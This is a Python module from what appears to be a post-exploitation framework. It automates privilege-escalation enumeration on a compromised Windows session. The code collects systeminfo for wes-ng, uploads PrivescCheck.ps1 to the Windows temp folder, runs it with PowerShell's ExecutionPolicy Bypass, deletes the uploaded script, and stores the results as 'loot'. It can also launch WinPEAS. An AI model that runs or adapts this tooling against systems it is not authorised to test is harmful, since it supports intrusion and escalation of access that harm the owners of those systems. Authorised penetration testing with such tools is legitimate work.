"""
PrivEsc Operation: Privilege escalation enumeration.

Ports Invoke-PrivEsc from Notnop.ps1:
1. systeminfo collection (for wes-ng offline analysis)
2. PrivescCheck.ps1 in-memory execution
3. WinPEAS execution
"""

from pathlib import Path

from .base import BaseOperation, save_loot_file
from .armory import get_script_path


async def run_privesc(op_id: str, session_id: str, params: dict):
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    # 1. systeminfo for wes-ng
    if params.get("systeminfo"):
        op.log("Collecting systeminfo for wes-ng...")
        await collect_systeminfo(session, op)

    # 2. PrivescCheck.ps1
    if params.get("privesc_check"):
        mode = params.get("privesc_check_mode", "extended")
        op.log(f"Running PrivescCheck.ps1 (mode: {mode})...")
        await run_privesc_check(session, op, mode)

    # 3. WinPEAS
    if params.get("winpeas"):
        op.log("Running WinPEAS...")
        from .collection import run_winpeas
        await run_winpeas(op_id, session_id, params)

    op.log("PrivEsc operation completed")


async def collect_systeminfo(session, op):
    """Collect systeminfo output for offline wes-ng analysis."""
    try:
        op.log_cmd("execute", "systeminfo.exe")
        result = await session.execute("systeminfo.exe", [], output=True)
        output = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if output:
            local = save_loot_file(op.op_id, op.session_id, "systeminfo.txt", output.encode())
            op.store_loot(
                "enumeration",
                "systeminfo.txt",
                file_path=local,
                content=output,
                description="systeminfo output for wes-ng analysis",
                size_bytes=len(output),
            )
            op.log(f"systeminfo collected ({len(output)} bytes)")
    except Exception as e:
        op.log(f"systeminfo collection failed: {e}", level="error")


async def run_privesc_check(session, op, mode: str):
    """Execute PrivescCheck.ps1 with appropriate flags."""
    script_path = get_script_path("PrivescCheck")
    if not script_path.exists():
        op.log("PrivescCheck.ps1 not found — set path in Settings > Scripts Directory", level="error")
        return

    mode_flags = {
        "basic": "-Extended",
        "extended": "-Extended",
        "risky": "-Extended -Risky",
        "audit": "-Extended -Audit",
        "experimental": "-Extended -Risky -Audit -Experimental",
    }
    flags = mode_flags.get(mode, "-Extended")

    remote_temp = r"C:\Windows\Temp\pc_tmp.ps1"

    try:
        op.log_cmd("upload", "PrivescCheck.ps1", dest=remote_temp)
        with open(script_path, "rb") as f:
            await session.upload(remote_temp, f.read())

        ps_cmd = f". {remote_temp}; Invoke-PrivescCheck {flags}"
        op.log_cmd("execute", "powershell.exe", ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd])
        result = await session.execute(
            "powershell.exe",
            ["-ExecutionPolicy", "Bypass", "-Command", ps_cmd],
            output=True,
        )

        # Clean up
        op.log_cmd("rm", remote_temp)
        await session.rm(remote_temp)

        output = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if output:
            local = save_loot_file(
                op.op_id, op.session_id, f"privesc_check_{mode}.txt", output.encode()
            )
            op.store_loot(
                "enumeration",
                f"PrivescCheck ({mode})",
                file_path=local,
                description=f"PrivescCheck results ({mode} mode)",
                size_bytes=len(output),
            )
            op.log(f"PrivescCheck output collected ({len(output)} bytes)")
            display = output[:102400]
            if len(output) > 102400:
                display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
            op.log(display, level="output")
        else:
            op.log("PrivescCheck produced no output", level="warn")
    except Exception as e:
        op.log(f"PrivescCheck execution failed: {e}", level="error")
